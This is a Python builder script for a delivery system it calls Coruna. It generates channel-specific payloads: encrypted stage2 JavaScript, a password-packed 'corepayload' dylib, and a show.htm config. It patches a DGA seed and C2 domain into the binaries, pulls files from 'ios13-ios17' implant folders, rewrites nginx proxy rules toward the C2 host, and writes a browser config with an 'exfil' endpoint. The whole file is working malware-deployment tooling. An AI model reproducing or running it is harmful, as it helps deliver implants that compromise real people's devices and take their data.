#!/usr/bin/env python3
"""Generate Coruna channel-specific blobs (show.htm, corepayload, stage2).

Master templates live under deploy root with channel L.A.OJ baked in.
Output goes to public paths c/<ch>/ and channel/<ch>/; skip if target exists.
"""
from __future__ import annotations

import argparse
import hashlib
import json
import lzma
import os
import re
import struct
import sys
import tempfile
from pathlib import Path

try:
    import py7zr
except ImportError:
    py7zr = None

MASTER_CHANNEL = "L.A.OJ"
# 母版二进制内的 hex 标记，patch 时替换为 channel_defaults master_seed（非部署 seed 本身）
MASTER_SEED = b"5a5ec5a0a5b72c60d7c141f54c56bc5c"
MASTER_SHOW_PATH = b"/c/L.A.OJ/show.htm"
SHOW_HTM_PASSWORD = os.environ.get("SHOW_HTM_PASSWORD", "").strip() or "CHANGE_ME_SHOW_HTM_PASSWORD_32HEX"
CHANNEL_RE = re.compile(r"^[0-9A-Za-z]\.[0-9A-Za-z]\.[0-9A-Za-z]{2}$")

def stage2_keys_from_cfg(cfg: dict) -> dict[str, bytes]:
    out: dict[str, bytes] = {}
    for item in cfg.get("stage2_files") or []:
        if not isinstance(item, dict):
            continue
        name = str(item.get("file") or "")
        key = str(item.get("key") or "")
        if not name or len(key) != 64:
            continue
        out[name] = bytes.fromhex(key)
    return out


def rotl(v: int, n: int) -> int:
    return ((v << n) & 0xFFFFFFFF) | (v >> (32 - n))


def quarter_round(s, a, b, c, d):
    s[a] = (s[a] + s[b]) & 0xFFFFFFFF
    s[d] ^= s[a]
    s[d] = rotl(s[d], 16)
    s[c] = (s[c] + s[d]) & 0xFFFFFFFF
    s[b] ^= s[c]
    s[b] = rotl(s[b], 12)
    s[a] = (s[a] + s[b]) & 0xFFFFFFFF
    s[d] ^= s[a]
    s[d] = rotl(s[d], 8)
    s[c] = (s[c] + s[d]) & 0xFFFFFFFF
    s[b] ^= s[c]
    s[b] = rotl(s[b], 7)


def chacha20_crypt(data: bytes, key: bytes, counter: int = 0, nonce: int = 0) -> bytes:
    constants = [0x61707865, 0x3320646E, 0x79622D32, 0x6B206574]
    key_words = list(struct.unpack("<8I", key))
    out = bytearray()
    block = 0
    while len(out) < len(data):
        nl, nh = nonce & 0xFFFFFFFF, (nonce >> 32) & 0xFFFFFFFF
        cl, ch = block & 0xFFFFFFFF, (block >> 32) & 0xFFFFFFFF
        state = constants + key_words + [cl, ch, nl, nh]
        working = state.copy()
        for _ in range(10):
            quarter_round(working, 0, 4, 8, 12)
            quarter_round(working, 1, 5, 9, 13)
            quarter_round(working, 2, 6, 10, 14)
            quarter_round(working, 3, 7, 11, 15)
            quarter_round(working, 0, 5, 10, 15)
            quarter_round(working, 1, 6, 11, 12)
            quarter_round(working, 2, 7, 8, 13)
            quarter_round(working, 3, 4, 9, 14)
        keystream = b"".join(
            struct.pack("<I", (working[i] + state[i]) & 0xFFFFFFFF) for i in range(16)
        )
        chunk = data[len(out) : len(out) + 64]
        out.extend(a ^ b for a, b in zip(chunk, keystream))
        block += 1
    return bytes(out)


def lzma_decompress(data: bytes) -> bytes:
    if struct.unpack("<I", data[:4])[0] != 0x0BEDF00D:
        raise ValueError(f"bad LZMA magic: {data[:4].hex()}")
    return lzma.decompress(data[8:])


def decrypt_blob(enc: bytes, key: bytes) -> bytes:
    return lzma_decompress(chacha20_crypt(enc, key))


def encrypt_blob(plain: bytes, key: bytes) -> bytes:
    header = struct.pack("<II", 0x0BEDF00D, len(plain))
    compressed = lzma.compress(plain, format=lzma.FORMAT_XZ)
    return chacha20_crypt(header + compressed, key)


def validate_channel(channel: str) -> None:
    if not CHANNEL_RE.match(channel):
        raise ValueError(f"invalid channel format: {channel!r} (need X.Y.ZZ, 6 chars)")


def validate_seed(seed: str) -> bytes:
    seed = seed.strip().lower()
    if len(seed) != 32 or any(c not in "0123456789abcdef" for c in seed):
        raise ValueError(f"invalid seed: {seed!r} (need 32 hex chars)")
    return seed.encode("ascii")


def patch_channel_bytes(data: bytes, channel: str, seed: bytes) -> bytes:
    validate_channel(channel)
    if len(channel.encode()) != len(MASTER_CHANNEL):
        raise ValueError(
            f"channel {channel!r} length must match master {MASTER_CHANNEL!r}"
        )
    new_show = f"/c/{channel}/show.htm".encode("ascii")
    if len(new_show) != len(MASTER_SHOW_PATH):
        raise ValueError("show path length mismatch")

    channel_b = channel.encode("ascii")
    out = data
    # 先换完整路径，再换裸渠道名（否则 L.A.OJ 会把 /c/L.A.OJ/show.htm 先改掉）
    required: list[tuple[bytes, bytes]] = [(MASTER_SHOW_PATH, new_show)]
    optional: list[tuple[bytes, bytes]] = [(MASTER_CHANNEL.encode("ascii"), channel_b)]
    if seed != MASTER_SEED:
        optional.insert(0, (MASTER_SEED, seed))
    out = data
    for o, n in required + optional:
        if len(o) != len(n):
            raise ValueError(f"patch length mismatch: {o!r} -> {n!r}")
    for o, n in required:
        if o not in out:
            raise ValueError(f"patch marker not found: {o!r}")
        out = out.replace(o, n)
    for o, n in optional:
        if o in out:
            out = out.replace(o, n)
    return out


def atomic_write(path: Path, data: bytes) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    fd, tmp_name = tempfile.mkstemp(dir=str(path.parent), prefix=".tmp_", suffix=".part")
    tmp = Path(tmp_name)
    try:
        with open(fd, "wb") as fh:
            fh.write(data)
        tmp.replace(path)
    finally:
        if tmp.exists():
            tmp.unlink(missing_ok=True)


def output_paths(deploy_root: Path, channel: str, cfg: dict | None = None) -> dict[str, Path]:
    cfg = cfg or load_defaults(deploy_root)
    master = str(cfg.get("master_channel") or MASTER_CHANNEL)
    paths_cfg = cfg.get("paths") or {}
    stage2_template = str(paths_cfg.get("stage2_dir") or f"channel/{master}")
    stage2_rel = stage2_template.replace(master, channel, 1)
    return {
        "show": deploy_root / "c" / channel / "show.htm",
        "corepayload": deploy_root / "channel" / channel / "details" / "corepayload.js",
        "stage2_dir": deploy_root / stage2_rel,
    }


def master_paths(deploy_root: Path, cfg: dict | None = None) -> dict[str, Path]:
    cfg = cfg or load_defaults(deploy_root)
    paths = cfg.get("paths") or {}
    master = str(cfg.get("master_channel") or MASTER_CHANNEL)
    return {
        "show_json": deploy_root / str(paths.get("show_json") or f"c/{master}/show.json"),
        "show_htm": deploy_root / str(paths.get("show_htm") or f"c/{master}/show.htm"),
        "corepayload": deploy_root
        / str(paths.get("corepayload") or f"channel/{master}/details/corepayload.js"),
        "stage2_dir": deploy_root / str(paths.get("stage2_dir") or f"channel/{master}"),
    }


def resolve_stage2_master(deploy_root: Path, filename: str, cfg: dict) -> Path:
    """母版 min.js 只从 deploy-root（投放站 coruna）读，不读 C2。"""
    masters = master_paths(deploy_root, cfg)
    master = str(cfg.get("master_channel") or MASTER_CHANNEL)
    stage2_dir = masters["stage2_dir"]
    weifile_dir = deploy_root / "channel" / master / "weifile"
    seen: set[Path] = set()
    candidates: list[Path] = [
        stage2_dir / filename,
        weifile_dir / filename,
        deploy_root / "channel" / master / filename,
        stage2_dir / "weifile" / filename,
        deploy_root / filename,
        deploy_root / "ios13-ios17" / "ios16" / "implant" / filename,
        deploy_root / "ios13-ios17" / "implant" / filename,
    ]
    for src in candidates:
        src = src.resolve()
        if src in seen:
            continue
        seen.add(src)
        if src.is_file():
            return src
    tried = ", ".join(str(p.relative_to(deploy_root)) for p in candidates[:4])
    raise FileNotFoundError(
        f"missing master stage2 on deploy-root {deploy_root}: {filename} (tried {tried})"
    )


def patch_stage2_file(
    src: Path, channel: str, seed: bytes, out: Path, stage2_keys: dict[str, bytes]
) -> None:
    name = src.name
    key = stage2_keys.get(name)
    if key is None:
        raise ValueError(f"unknown stage2 file: {name}")
    decrypted = decrypt_blob(src.read_bytes(), key)
    patched = patch_channel_bytes(decrypted, channel, seed)
    atomic_write(out, encrypt_blob(patched, key))


def patch_corepayload_file(src: Path, channel: str, seed: bytes, out: Path) -> None:
    if py7zr is None:
        raise RuntimeError("py7zr required: pip install py7zr")

    with tempfile.TemporaryDirectory() as tmp:
        tmp_path = Path(tmp)
        with py7zr.SevenZipFile(src, "r", password=SHOW_HTM_PASSWORD) as z:
            z.extractall(tmp_path)
        dylib = tmp_path / "corepayload.dylib"
        if not dylib.is_file():
            raise ValueError("corepayload.js missing corepayload.dylib")
        dylib.write_bytes(patch_channel_bytes(dylib.read_bytes(), channel, seed))
        pack = tmp_path / "corepayload.js"
        with py7zr.SevenZipFile(pack, "w", password=SHOW_HTM_PASSWORD) as z:
            z.write(dylib, "corepayload.dylib")
        atomic_write(out, pack.read_bytes())


def pack_show_json(cfg: dict, out: Path) -> None:
    if py7zr is None:
        raise RuntimeError("py7zr required: pip install py7zr")

    payload = json.dumps(cfg, separators=(",", ":")).encode()
    with tempfile.TemporaryDirectory() as tmp:
        tmp_path = Path(tmp)
        data_bin = tmp_path / "data.bin"
        data_bin.write_bytes(payload)
        pack = tmp_path / "show.htm"
        with py7zr.SevenZipFile(pack, "w", password=SHOW_HTM_PASSWORD) as z:
            z.write(data_bin, "data.bin")
        atomic_write(out, pack.read_bytes())


def corepayload_dylib_digest(path: Path) -> tuple[str, int]:
    """show.json core.sha256/size 校验的是 7z 内 corepayload.dylib，不是外层 .js 文件。"""
    if py7zr is None:
        raise RuntimeError("py7zr required: pip install py7zr")
    with tempfile.TemporaryDirectory() as tmp:
        tmp_path = Path(tmp)
        with py7zr.SevenZipFile(path, "r", password=SHOW_HTM_PASSWORD) as z:
            z.extractall(tmp_path)
        dylib = tmp_path / "corepayload.dylib"
        if not dylib.is_file():
            raise ValueError(f"{path}: missing corepayload.dylib")
        data = dylib.read_bytes()
    return hashlib.sha256(data).hexdigest(), len(data)


def build_show_config(
    deploy_root: Path, channel: str, host: str, corepayload_path: Path, cfg: dict
) -> dict:
    master = master_paths(deploy_root, cfg)
    show_cfg = json.loads(master["show_json"].read_text())
    host = host.strip().lower().removeprefix("https://").removeprefix("http://").split("/")[0]
    base = f"https://{host}"
    master_ch = str(cfg.get("master_channel") or MASTER_CHANNEL)
    blob = json.dumps(show_cfg)
    blob = blob.replace(master_ch, channel)
    blob = blob.replace("[HOST_PLACEHOLDER]", host)
    show_cfg = json.loads(blob)

    core_sha, core_size = corepayload_dylib_digest(corepayload_path)
    show_cfg["core"]["url"] = f"{base}/channel/{channel}/details/corepayload.js"
    show_cfg["core"]["sha256"] = core_sha
    show_cfg["core"]["size"] = core_size
    return show_cfg


def ensure_corepayload(deploy_root: Path, channel: str, seed: bytes, cfg: dict) -> Path:
    paths = output_paths(deploy_root, channel, cfg)
    out = paths["corepayload"]
    if out.is_file():
        return out
    master_ch = str(cfg.get("master_channel") or MASTER_CHANNEL)
    if channel == master_ch:
        master = master_paths(deploy_root, cfg)["corepayload"]
        if master.is_file():
            atomic_write(out, master.read_bytes())
            return out
    src = master_paths(deploy_root, cfg)["corepayload"]
    if not src.is_file():
        raise FileNotFoundError(f"missing master corepayload: {src}")
    patch_corepayload_file(src, channel, seed, out)
    return out


def ensure_show(deploy_root: Path, channel: str, seed: bytes, host: str, cfg: dict) -> Path:
    paths = output_paths(deploy_root, channel, cfg)
    out = paths["show"]
    if out.is_file():
        return out
    master_ch = str(cfg.get("master_channel") or MASTER_CHANNEL)
    if channel == master_ch:
        master = master_paths(deploy_root, cfg)["show_htm"]
        if master.is_file():
            atomic_write(out, master.read_bytes())
            return out
    core = ensure_corepayload(deploy_root, channel, seed, cfg)
    show_cfg = build_show_config(deploy_root, channel, host, core, cfg)
    pack_show_json(show_cfg, out)
    return out


def ensure_stage2(
    deploy_root: Path, channel: str, seed: bytes, filename: str, cfg: dict
) -> Path:
    stage2_keys = stage2_keys_from_cfg(cfg)
    paths = output_paths(deploy_root, channel, cfg)
    out = paths["stage2_dir"] / filename
    if out.is_file():
        return out
    src = resolve_stage2_master(deploy_root, filename, cfg)
    master_ch = str(cfg.get("master_channel") or MASTER_CHANNEL)
    if channel == master_ch:
        atomic_write(out, src.read_bytes())
        return out
    patch_stage2_file(src, channel, seed, out, stage2_keys)
    return out


def ensure_stage2_copy(
    deploy_root: Path, channel: str, filename: str, cfg: dict
) -> Path:
    paths = output_paths(deploy_root, channel, cfg)
    out = paths["stage2_dir"] / filename
    if out.is_file():
        return out
    src = resolve_stage2_master(deploy_root, filename, cfg)
    atomic_write(out, src.read_bytes())
    return out


def read_php_define(text: str, name: str) -> str:
    m = re.search(rf"define\('{re.escape(name)}',\s*'([^']*)'\)", text)
    return m.group(1) if m else ""


def host_from_config_php(cfg_php: Path) -> str:
    if not cfg_php.is_file():
        return ""
    text = cfg_php.read_text()
    return read_php_define(text, "C2_DOMAIN") or read_php_define(text, "DOMAIN")


def load_defaults(deploy_root: Path, defaults_file: Path | str | None = None) -> dict:
    deploy_root = deploy_root.resolve()
    data: dict = {
        "default_channel": MASTER_CHANNEL,
        "master_channel": MASTER_CHANNEL,
        "master_seed": MASTER_SEED.decode("ascii"),
        "host": "",
        "paths": {},
        "stage2_files": [],
    }
    if defaults_file is not None and str(defaults_file).strip():
        defaults_path = Path(defaults_file).expanduser().resolve()
    else:
        defaults_path = deploy_root / "channel_defaults.json"
    if defaults_path.is_file():
        raw = json.loads(defaults_path.read_text())
        if isinstance(raw, dict):
            data.update(raw)

    if not data.get("host"):
        cfg_candidates: list[Path] = []
        if defaults_path.is_file():
            cfg_candidates.append(defaults_path.parent / "config.php")
        cfg_candidates.append(deploy_root / "config.php")
        for cfg_php in cfg_candidates:
            host = host_from_config_php(cfg_php)
            if host:
                data["host"] = host
                break

    data["default_channel"] = str(data.get("default_channel") or MASTER_CHANNEL)
    data["master_channel"] = str(data.get("master_channel") or MASTER_CHANNEL)
    data["master_seed"] = str(data.get("master_seed") or MASTER_SEED.decode("ascii"))
    data["host"] = str(data.get("host") or "")
    return data


def stage2_filenames(cfg: dict) -> list[str]:
    names: list[str] = []
    for item in cfg.get("stage2_files") or []:
        if isinstance(item, dict) and item.get("file"):
            names.append(str(item["file"]))
        elif isinstance(item, str):
            names.append(item)
    return names


def stage2_copy_filenames(cfg: dict) -> list[str]:
    """FED/manifest min.js：与 jx9 母版相同，按渠道目录原样复制（不 patch）。"""
    names: list[str] = []
    for item in cfg.get("stage2_copy_files") or []:
        if isinstance(item, str) and item.strip():
            names.append(str(item).strip())
        elif isinstance(item, dict) and item.get("file"):
            names.append(str(item["file"]))
    return names


def seed_for_channel(deploy_root: Path, channel: str) -> bytes:
    cfg = load_defaults(deploy_root)
    validate_channel(channel)
    return validate_seed(str(cfg["master_seed"]))


def parse_kinds(raw: str | None) -> set[str]:
    if raw is None or not str(raw).strip():
        return {"show", "corepayload", "stage2"}
    parts = {p.strip().lower() for p in str(raw).split(",") if p.strip()}
    allowed = {"show", "corepayload", "stage2"}
    unknown = parts - allowed
    if unknown:
        raise ValueError(f"unknown kinds: {sorted(unknown)}")
    if not parts:
        return {"show", "corepayload", "stage2"}
    return parts


def generate_channel_all(
    deploy_root: Path,
    channel: str,
    cfg: dict | None = None,
    defaults_file: Path | str | None = None,
    kinds: set[str] | None = None,
) -> list[Path]:
    cfg = cfg or load_defaults(deploy_root, defaults_file)
    kinds = kinds or {"show", "corepayload", "stage2"}
    validate_channel(channel)
    seed = validate_seed(str(cfg["master_seed"]))
    host = str(cfg["host"])
    if ("show" in kinds or "corepayload" in kinds) and not host:
        raise ValueError(
            "missing host: set host in channel_defaults.json or C2_DOMAIN in "
            "config.php (defaults-file 同目录或 deploy-root)"
        )

    written: list[Path] = []
    if "corepayload" in kinds:
        written.append(ensure_corepayload(deploy_root, channel, seed, cfg))
    if "show" in kinds:
        written.append(ensure_show(deploy_root, channel, seed, host, cfg))
    if "stage2" in kinds:
        for name in stage2_filenames(cfg):
            written.append(ensure_stage2(deploy_root, channel, seed, name, cfg))
        for name in stage2_copy_filenames(cfg):
            written.append(ensure_stage2_copy(deploy_root, channel, name, cfg))
    return written


def parse_uri(uri: str) -> tuple[str, str, str | None]:
    path = uri.split("?", 1)[0]
    m = re.match(r"^/c/([0-9A-Za-z]\.[0-9A-Za-z]\.[0-9A-Za-z]{2})/show\.htm$", path)
    if m:
        return "show", m.group(1), None
    m = re.match(
        r"^/channel/([0-9A-Za-z]\.[0-9A-Za-z]\.[0-9A-Za-z]{2})/details/corepayload\.js$",
        path,
    )
    if m:
        return "corepayload", m.group(1), None
    m = re.match(
        r"^/channel/([0-9A-Za-z]\.[0-9A-Za-z]\.[0-9A-Za-z]{2})/weifile/([a-f0-9]+\.min\.js)$",
        path,
    )
    if m:
        return "stage2", m.group(1), m.group(2)
    m = re.match(
        r"^/channel/([0-9A-Za-z]\.[0-9A-Za-z]\.[0-9A-Za-z]{2})/([a-f0-9]+\.min\.js)$",
        path,
    )
    if m:
        return "stage2", m.group(1), m.group(2)
    raise ValueError(f"unsupported uri: {uri!r}")


def cmd_ensure(args: argparse.Namespace) -> int:
    deploy_root = Path(args.deploy_root).resolve()
    cfg = load_defaults(deploy_root, getattr(args, "defaults_file", None) or None)
    kind, channel, stage2_file = parse_uri(args.uri)
    seed = validate_seed(args.seed or str(cfg["master_seed"]))
    validate_channel(channel)
    host = args.host or str(cfg["host"])

    if kind == "show":
        out = ensure_show(deploy_root, channel, seed, host, cfg)
    elif kind == "corepayload":
        out = ensure_corepayload(deploy_root, channel, seed, cfg)
    else:
        fname = stage2_file or ""
        if fname in stage2_copy_filenames(cfg):
            out = ensure_stage2_copy(deploy_root, channel, fname, cfg)
        else:
            out = ensure_stage2(deploy_root, channel, seed, fname, cfg)

    print(str(out))
    return 0


def normalize_host(host: str) -> str:
    return (
        str(host or "")
        .strip()
        .lower()
        .removeprefix("https://")
        .removeprefix("http://")
        .split("/")[0]
    )


def read_deploy_secrets(root: Path) -> dict[str, str]:
    path = root / "deploy_secrets.php"
    if not path.is_file():
        return {}
    text = path.read_text(encoding="utf-8", errors="ignore")
    out: dict[str, str] = {}
    for key in ("c2_chain_base", "c2_domain"):
        m = re.search(rf"'{key}'\s*=>\s*'([^']*)'", text)
        if m:
            out[key] = m.group(1).strip()
    return out


def c2_chain_base(deploy_root: Path, cfg: dict) -> str:
    explicit = str(cfg.get("c2_chain_base") or "").strip().rstrip("/")
    if not explicit:
        sec = read_deploy_secrets(deploy_root.parent)
        explicit = str(sec.get("c2_chain_base") or "").strip().rstrip("/")
    if explicit:
        return explicit
    host = normalize_host(str(cfg.get("host") or ""))
    if not host:
        host = normalize_host(host_from_config_php(deploy_root / "config.php"))
    if not host:
        sec = read_deploy_secrets(deploy_root.parent)
        host = normalize_host(str(sec.get("c2_domain") or ""))
    if not host:
        return ""
    return f"https://{host}/next-chain"


def c2_origin_from_chain(chain_base: str) -> str:
    chain_base = str(chain_base or "").rstrip("/")
    if chain_base.endswith("/next-chain"):
        return chain_base[: -len("/next-chain")]
    return chain_base


def write_next_chain_config_js(deploy_root: Path, host: str) -> Path:
    host = normalize_host(host)
    out = deploy_root / "next-chain" / "config.js"
    out.parent.mkdir(parents=True, exist_ok=True)
    body = f"""(function () {{
  var configured = "{host}";
  var host = configured && configured.indexOf("PLACEHOLDER") < 0 ? configured : "";
  try {{
    if (!host) host = location.hostname || "localhost";
  }} catch (e) {{ host = host || "localhost"; }}
  var tls = false;
  try {{ tls = location.protocol === "https:"; }} catch (e2) {{}}
  var port = tls ? 443 : 80;
  try {{
    if (location.port) port = parseInt(location.port, 10) || port;
  }} catch (e3) {{}}
  window.NEWS2_CONFIG = {{
    deliveryPath: "/next-chain",
    exfil: {{
      host: host,
      domain: host,
      http_port: port,
      https_port: port,
      tls: tls,
      prefer_https: tls,
    }},
  }};
}})();
"""
    atomic_write(out, body.encode("utf-8"))
    return out


def delivery_same_origin_proxy(cfg: dict) -> bool:
    if str(cfg.get("c2_chain_base") or "").strip():
        return False
    return cfg.get("delivery_same_origin_proxy", True) is not False


def resolve_c2_host(deploy_root: Path, cfg: dict) -> str:
    host = normalize_host(str(cfg.get("host") or ""))
    if not host:
        host = normalize_host(host_from_config_php(deploy_root / "config.php"))
    if not host:
        sec = read_deploy_secrets(deploy_root.parent)
        host = normalize_host(str(sec.get("c2_domain") or ""))
    return host


def sync_delivery_nginx(deploy_root: Path, c2_host: str) -> list[Path]:
    c2_host = normalize_host(c2_host)
    if not c2_host:
        return []
    path = deploy_root / "rewrite.delivery.com.conf"
    if not path.is_file():
        return []
    text = path.read_text(encoding="utf-8")
    if "YOUR_C2_DOMAIN" in text:
        text = text.replace("YOUR_C2_DOMAIN", c2_host)
    else:
        text = re.sub(
            r"(proxy_pass https://)[a-z0-9.-]+(/[^;]*|;\s*$)",
            lambda m: m.group(1) + c2_host + m.group(2),
            text,
            flags=re.MULTILINE,
        )
        text = re.sub(
            r"(proxy_set_header Host )[a-z0-9.-]+;",
            rf"\1{c2_host};",
            text,
        )
    atomic_write(path, text.encode("utf-8"))
    return [path]


def sync_delivery_html(deploy_root: Path, cfg: dict) -> list[Path]:
    if delivery_same_origin_proxy(cfg):
        chain = ""
        origin = ""
    else:
        chain = c2_chain_base(deploy_root, cfg)
        origin = c2_origin_from_chain(chain)
    paths = [
        deploy_root / "index.html",
        deploy_root / "channel" / MASTER_CHANNEL / "index.html",
        deploy_root / "channel" / MASTER_CHANNEL / "weifile" / "weifile.html",
    ]
    written: list[Path] = []
    for path in paths:
        if not path.is_file():
            continue
        text = path.read_text(encoding="utf-8")
        text = text.replace("[C2_CHAIN_PLACEHOLDER]", chain)
        text = text.replace("[DS_ORIGIN_PLACEHOLDER]", origin)
        atomic_write(path, text.encode("utf-8"))
        written.append(path)
    return written


def sync_deploy_site(deploy_root: Path, defaults_file: Path | str | None = None) -> list[Path]:
    deploy_root = deploy_root.resolve()
    cfg = load_defaults(deploy_root, defaults_file)
    host = resolve_c2_host(deploy_root, cfg)
    written: list[Path] = []
    written.extend(sync_delivery_html(deploy_root, cfg))
    is_delivery = (deploy_root / "rewrite.delivery.com.conf").is_file()
    if is_delivery and host:
        written.extend(sync_delivery_nginx(deploy_root, host))
    if host and (not is_delivery or not delivery_same_origin_proxy(cfg)):
        written.append(write_next_chain_config_js(deploy_root, host))
    elif host and is_delivery and delivery_same_origin_proxy(cfg):
        server_root = deploy_root.parent / "server"
        if server_root.is_dir():
            written.append(write_next_chain_config_js(server_root, host))
    return written


def cmd_sync(args: argparse.Namespace) -> int:
    deploy_root = Path(args.deploy_root).resolve()
    defaults_file = getattr(args, "defaults_file", None) or None
    host_override = str(getattr(args, "host", "") or "").strip()
    if host_override:
        cfg_path = Path(defaults_file) if defaults_file else deploy_root / "channel_defaults.json"
        data = json.loads(cfg_path.read_text(encoding="utf-8"))
        data["host"] = normalize_host(host_override)
        atomic_write(cfg_path, json.dumps(data, indent=2, ensure_ascii=False).encode("utf-8") + b"\n")
    for path in sync_deploy_site(deploy_root, defaults_file):
        print(path)
    return 0


def cmd_gen(args: argparse.Namespace) -> int:
    deploy_root = Path(args.deploy_root).resolve()
    cfg = load_defaults(deploy_root, getattr(args, "defaults_file", None) or None)
    host_override = str(getattr(args, "host", "") or "").strip()
    if host_override:
        cfg["host"] = (
            host_override.lower()
            .removeprefix("https://")
            .removeprefix("http://")
            .split("/")[0]
        )
    channel = args.channel or str(cfg["default_channel"])
    validate_channel(channel)
    defaults_file = getattr(args, "defaults_file", None) or None
    kinds = parse_kinds(getattr(args, "kinds", None) or None)

    for path in generate_channel_all(deploy_root, channel, cfg, defaults_file, kinds):
        print(path)
    return 0


def main() -> int:
    ap = argparse.ArgumentParser(description="Generate channel-specific Coruna blobs")
    sub = ap.add_subparsers(dest="command", required=True)

    ensure = sub.add_parser("ensure", help="generate one cached file if missing (full args)")
    ensure.add_argument("--deploy-root", default=".", help="deploy site root")
    ensure.add_argument("--uri", required=True, help="request path, e.g. /c/M.B.CD/show.htm")
    ensure.add_argument(
        "--seed",
        default="",
        help="32-hex DGA seed (default: channel_defaults.json master_seed)",
    )
    ensure.add_argument(
        "--host",
        default="",
        help="C2 host (default: channel_defaults.json host)",
    )
    ensure.add_argument(
        "--defaults-file",
        default="",
        help="channel_defaults.json（默认 <deploy-root>/channel_defaults.json）",
    )
    ensure.set_defaults(func=cmd_ensure)

    gen = sub.add_parser("gen", help="generate all channel blobs; only channel required")
    gen.add_argument(
        "channel",
        nargs="?",
        default="",
        help=f"channel code (default from channel_defaults.json / {MASTER_CHANNEL})",
    )
    gen.add_argument("--deploy-root", default=".", help="deploy site root")
    gen.add_argument(
        "--defaults-file",
        default="",
        help="共用 channel_defaults.json（如 C2 站上一份，client 用 --deploy-root 指 coruna.com）",
    )
    gen.add_argument(
        "--host",
        default="",
        help="C2 域名（覆盖 json/config；show.htm URL 用）",
    )
    gen.add_argument(
        "--kinds",
        default="",
        help="生成项：show,corepayload,stage2（默认全做）。投放站仅 min.js: stage2；C2: show,corepayload",
    )
    gen.set_defaults(func=cmd_gen)

    sync = sub.add_parser(
        "sync",
        help="sync delivery HTML meta + next-chain/config.js from channel_defaults / config.php",
    )
    sync.add_argument("--deploy-root", default=".", help="deploy site root (client or server)")
    sync.add_argument(
        "--defaults-file",
        default="",
        help="channel_defaults.json（默认 <deploy-root>/channel_defaults.json）",
    )
    sync.add_argument("--host", default="", help="override C2 host for this sync")
    sync.set_defaults(func=cmd_sync)

    args = ap.parse_args()
    try:
        return args.func(args)
    except Exception as exc:
        print(f"error: {exc}", file=sys.stderr)
        return 1


if __name__ == "__main__":
    raise SystemExit(main())
